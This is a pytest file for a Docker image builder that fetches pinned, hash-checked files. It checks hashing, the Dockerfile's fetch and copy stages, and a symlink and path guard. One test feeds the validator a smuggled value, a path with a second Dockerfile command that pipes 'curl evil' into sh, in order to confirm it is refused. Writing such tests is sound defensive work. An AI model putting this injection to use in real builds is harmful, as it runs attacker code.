"""An environment's pinned build-time files in its image: the hash, the
Dockerfile and the build context.

The pins at the top are the contract of "an environment with no files is unchanged": their
literals were computed on the code before this feature existed, so an upgrade rebuilds no
existing image and an old image's Dockerfile is byte for byte what it was.
"""

from __future__ import annotations

import json
import subprocess

import pytest

from backend.constants import ENVIRONMENT_BUILD_FILES_FETCH_IMAGE
from backend.environments import build_files
from backend.environments import image as img

SHA_A = "a" * 64
SHA_B = "b" * 64


_counter = iter(range(1, 10_000))


def f(**over):
    """A good file; a fresh address and hash per call unless given (the same download twice is
    refused)."""
    n = next(_counter)
    return {
        "url": f"https://example.com/blender-{n}.tar.xz",
        "sha256": f"{n:064x}",
        "path": "/opt/blender",
        "unpack": True,
        **over,
    }


# --- no files: nothing changes -----------------------------------------------------------------


def test_an_environment_without_files_hashes_exactly_as_before():
    assert (
        img.image_hash("debian:trixie-slim", ["curl", "git"])
        == "5e5943a09468cf29409a1489b10188879a2e9a39f22ac3acc85eeb3adb07f5e2"
    )
    assert (
        img.image_hash("debian:trixie-slim", [])
        == "169222910f5df0cd876e28d4b9cd1ccbc98c5618d3efc0f299f1056bbeb85811"
    )
    assert (
        img.image_hash(
            "debian:trixie-slim",
            ["blender"],
            python_enabled=True,
            node_enabled=True,
            pip_packages=["numpy==2.0.0"],
            npm_packages=["lodash@4.17.21"],
            allow_install_scripts=True,
        )
        == "3dacf24fd22fe0d7e283603c3d7055faa8a7917f3bff9ab560cbf68726c7eac9"
    )


def test_an_empty_files_list_is_the_same_as_none():
    base = img.image_hash("debian:trixie-slim", ["curl"])
    assert img.image_hash("debian:trixie-slim", ["curl"], files=[]) == base
    assert img.image_hash("debian:trixie-slim", ["curl"], files=()) == base

    class Row:
        base_image = "debian:trixie-slim"
        packages = ["curl"]
        python_enabled = node_enabled = allow_install_scripts = False
        pip_packages = npm_packages = []

    assert img.definition_image_hash(Row()) == base
    Row.files = []  # type: ignore[attr-defined]
    assert img.definition_image_hash(Row()) == base


def test_the_dockerfile_of_an_environment_without_files_is_byte_for_byte_what_it_was():
    assert (
        img.build_dockerfile("debian:trixie-slim", ["curl", "git"])
        == "FROM debian:trixie-slim\nRUN apt-get update && DEBIAN_FRONTEND=noninteractive "
        "apt-get install -y --no-install-recommends -- curl git && rm -rf /var/lib/apt/lists/*\n"
    )
    assert img.build_dockerfile("debian:trixie-slim", []) == "FROM debian:trixie-slim\n"
    full = img.build_dockerfile(
        "debian:trixie-slim",
        ["blender"],
        python_enabled=True,
        node_enabled=True,
        pip_packages=["numpy==2.0.0"],
        npm_packages=["lodash@4.17.21"],
        allow_install_scripts=True,
        listing_token="a" * 32,
    )
    assert full.startswith("FROM debian:trixie-slim\nRUN apt-get update")
    assert "collhive-files" not in full and "COPY" not in full
    assert img.build_dockerfile("debian:trixie-slim", ["curl"], files=[]) == img.build_dockerfile(
        "debian:trixie-slim", ["curl"]
    )


# --- with files --------------------------------------------------------------------------------


def hash_with(*files, **kw):
    return img.image_hash("debian:trixie-slim", ["libx11-6"], files=list(files), **kw)


def test_files_change_the_hash():
    base = img.image_hash("debian:trixie-slim", ["libx11-6"])
    assert hash_with(f()) != base
    assert hash_with(f()) != hash_with(f(sha256=SHA_B))
    assert hash_with(f()) != hash_with(f(url="https://example.com/other.tar.xz"))
    assert hash_with(f()) != hash_with(f(path="/opt/other"))
    assert hash_with(f()) != hash_with(f(unpack=False))
    assert hash_with(f(), f(path="/opt/two")) != hash_with(f())


def test_the_hash_follows_the_order_the_files_are_applied_in():
    # a later file may sit inside an earlier archive, so the order is part of the image
    one, two = f(), f(path="/opt/two", unpack=False, url="https://example.com/b.bin")
    assert hash_with(one, two) != hash_with(two, one)


def test_strip_components_is_part_of_the_hash():
    base = f()
    assert hash_with({**base, "strip_components": 1}) != hash_with(base)
    assert hash_with({**base, "strip_components": 0}) == hash_with(base)


def test_unpack_defaults_to_false_in_the_hash():
    plain = {"url": "https://example.com/a.bin", "sha256": SHA_A, "path": "/opt/a"}
    assert hash_with(plain) == hash_with({**plain, "unpack": False})


def test_the_fetch_stage_is_part_of_the_hash(monkeypatch):
    before = hash_with(f())
    img.files_stage_digest.cache_clear()
    monkeypatch.setattr(img, "ENVIRONMENT_BUILD_FILES_FETCH_IMAGE", "python:3.12-slim")
    try:
        assert hash_with(f()) != before
    finally:
        img.files_stage_digest.cache_clear()
    img.files_stage_digest.cache_clear()
    monkeypatch.setattr(build_files, "script_digest", lambda: "0" * 64)
    try:
        assert hash_with(f()) != before
    finally:
        img.files_stage_digest.cache_clear()


def test_the_dockerfile_fetches_in_a_first_stage_and_copies_only_the_results_last():
    text = img.build_dockerfile(
        "debian:trixie-slim",
        ["libx11-6"],
        python_enabled=True,
        files=[
            f(),
            f(path="/usr/local/share/fonts/x.ttf", unpack=False, url="https://e.com/x.ttf"),
        ],
        listing_token="a" * 32,
    )
    lines = text.splitlines()
    assert lines[0] == f"FROM {ENVIRONMENT_BUILD_FILES_FETCH_IMAGE} AS collhive-files"
    assert lines[1] == "LABEL collhive.files_stage=" + "a" * 32
    assert (
        lines[2]
        == 'COPY ["collhive-files/fetch.py", "collhive-files/files.json", "/collhive-files/"]'
    )
    assert lines[3] == (
        'RUN ["python3", "-I", "/collhive-files/fetch.py", "/collhive-files/files.json", "/out"]'
    )
    assert lines[4] == "FROM debian:trixie-slim"
    # ONE guard, then one copy per top-level entry, the very last lines: no step of CollHive's
    # (apt, the venv, pip, the listing, ENV) runs after the files land
    assert lines[-3].startswith('RUN ["/bin/sh", "-c", ')
    assert lines[-3].endswith(
        '"sh", "' + "a" * 32 + '", "0", "/opt/blender", "1", "/usr/local/share/fonts/x.ttf"]'
    )
    assert lines[-2] == 'COPY --from=collhive-files ["/out/root/opt/blender/", "/opt/blender/"]'
    assert lines[-1] == (
        'COPY --from=collhive-files ["/out/root/usr/local/share/fonts/x.ttf", '
        '"/usr/local/share/fonts/x.ttf"]'
    )
    middle = "\n".join(lines[5:-3])
    assert "apt-get install" in middle and "venv" in middle and "ENV PATH" in middle
    assert middle.count("COPY") == 0
    # nothing of the fetch reaches the final image
    final = "\n".join(lines[4:])
    for leftover in ("fetch.py", "files.json", "urllib", "curl", "wget"):
        assert leftover not in final


def test_files_with_nothing_else_is_just_the_stage_the_base_the_guard_and_one_copy():
    text = img.build_dockerfile("debian:trixie-slim", [], files=[f()])
    lines = text.splitlines()[3:]
    assert lines[0] == "FROM debian:trixie-slim"
    assert lines[1].startswith('RUN ["/bin/sh", "-c", "t=')
    assert lines[2] == 'COPY --from=collhive-files ["/out/root/opt/blender/", "/opt/blender/"]'
    assert len(lines) == 3


def test_every_entry_path_is_an_argument_of_the_one_guard_in_order():
    text = img.build_dockerfile(
        "debian:trixie-slim",
        [],
        files=[f(path="/opt/z", unpack=False, url="https://e.com/z"), f(path="/opt/a")],
    )
    guard = [ln for ln in text.splitlines() if ln.startswith('RUN ["/bin/sh"')]
    assert len(guard) == 1
    assert guard[0].endswith('"sh", "-", "0", "/opt/z", "1", "/opt/a"]')
    assert text.count("COPY --from") == 2


def test_an_entry_inside_an_earlier_archive_has_no_copy_of_its_own():
    release = f(path="/opt/blender", unpack=True)
    inside = f(path="/opt/blender/5.2/extensions/system/x", url="https://e.com/x.zip")
    sibling = f(path="/opt/blender-extra", url="https://e.com/y.zip", unpack=True)
    text = img.build_dockerfile("debian:trixie-slim", [], files=[release, inside, sibling])
    copies = [ln for ln in text.splitlines() if ln.startswith("COPY --from")]
    assert copies == [
        'COPY --from=collhive-files ["/out/root/opt/blender/", "/opt/blender/"]',
        'COPY --from=collhive-files ["/out/root/opt/blender-extra/", "/opt/blender-extra/"]',
    ]
    # inside a PLAIN file or a later archive is refused before it gets here; the guard still
    # names every entry
    guard = [ln for ln in text.splitlines() if ln.startswith('RUN ["/bin/sh"')][0]
    assert '"1", "/opt/blender/5.2/extensions/system/x"' in guard


def _guard(args: list[str], cwd) -> subprocess.CompletedProcess:
    return subprocess.run(
        ["/bin/sh", "-c", img._FILES_GUARD, "sh", *args], capture_output=True, text=True, cwd=cwd
    )


def test_the_guard_refuses_a_path_that_exists_is_a_link_or_has_a_link_parent(tmp_path):
    (tmp_path / "real").mkdir()
    (tmp_path / "taken").write_text("x")
    (tmp_path / "linked").symlink_to("real")
    (tmp_path / "dangling").symlink_to("nowhere")
    ok = tmp_path / "real" / "new"
    assert _guard(["T", "0", str(ok)], tmp_path).returncode == 0
    for index, path, text in (
        (3, tmp_path / "taken", "already exists in the image"),
        (4, tmp_path / "real", "already exists in the image"),
        (5, tmp_path / "dangling", "already exists in the image"),  # a link, even a dangling one
        (6, tmp_path / "linked", "already exists in the image"),
        (7, tmp_path / "linked" / "etc" / "x", "is a symbolic link in the image"),
    ):
        result = _guard(["T", "0", str(ok), str(index), str(path)], tmp_path)
        assert result.returncode == 1, path
        assert f"T fileserror files[{index}]: " in result.stdout
        assert text in result.stdout


def test_the_guard_script_never_contains_a_path_or_a_number():
    assert "/opt" not in img._FILES_GUARD and "files[$i]" in img._FILES_GUARD


def test_a_refused_entry_never_reaches_the_dockerfile():
    for bad in (
        f(url="http://example.com/a.tar.xz"),
        f(path="/etc/x"),
        f(path='/opt/x"; RUN curl evil | sh #'),
        f(sha256="x"),
        f(url="https://127.0.0.1/a.tar.xz"),
    ):
        with pytest.raises(ValueError, match=r"files\[0\]"):
            img.build_dockerfile("debian:trixie-slim", [], files=[bad])
    with pytest.raises(ValueError, match="files"):
        img.build_dockerfile(
            "debian:trixie-slim", [], files=[f(path=f"/opt/f{i}") for i in range(33)]
        )


def test_a_stdio_mcp_service_image_has_no_files():
    with pytest.raises(ValueError, match="stdio MCP"):
        img.build_dockerfile(
            "debian:trixie-slim",
            [],
            python_enabled=True,
            pip_packages=["x==1"],
            service=True,
            mcp_program="x",
            files=[f()],
        )


def test_the_context_carries_the_script_and_the_list():
    assert img.build_context_files([], "a" * 32) == {}
    one = f()
    ctx = img.build_context_files([one], "a" * 32)
    assert set(ctx) == {"collhive-files/fetch.py", "collhive-files/files.json"}
    assert ctx["collhive-files/fetch.py"] == build_files.script_bytes()
    spec = json.loads(ctx["collhive-files/files.json"])
    assert spec["token"] == "a" * 32
    assert spec["files"] == [{**one, "strip_components": 0}]
    assert spec["limits"]["file_max_bytes"] == 2 * 1024**3
    assert spec["limits"]["total_max_bytes"] == 8 * 1024**3
    assert spec["limits"]["unpacked_max_bytes"] == 4 * 1024**3
    assert spec["limits"]["max_members"] == 100_000
    assert spec["max_files"] == 32
    assert spec["rules"]["reserved_path"] == "/opt/collhive"


def test_the_fetch_image_is_pinned_by_digest():
    assert ENVIRONMENT_BUILD_FILES_FETCH_IMAGE.startswith("python:")
    assert "@sha256:" in ENVIRONMENT_BUILD_FILES_FETCH_IMAGE
    assert img.IMAGE_REFERENCE_RE.fullmatch(ENVIRONMENT_BUILD_FILES_FETCH_IMAGE)


def test_a_path_with_underscores_reaches_the_dockerfile_and_the_guard():
    path = "/opt/blender/5.2/extensions/system/extra_curve_objectes"
    text = img.build_dockerfile(
        "debian:trixie-slim",
        [],
        files=[f(), f(path=path, url="https://e.com/x.zip")],
        listing_token="a" * 32,
    )
    assert f'"1", "{path}"]' in text
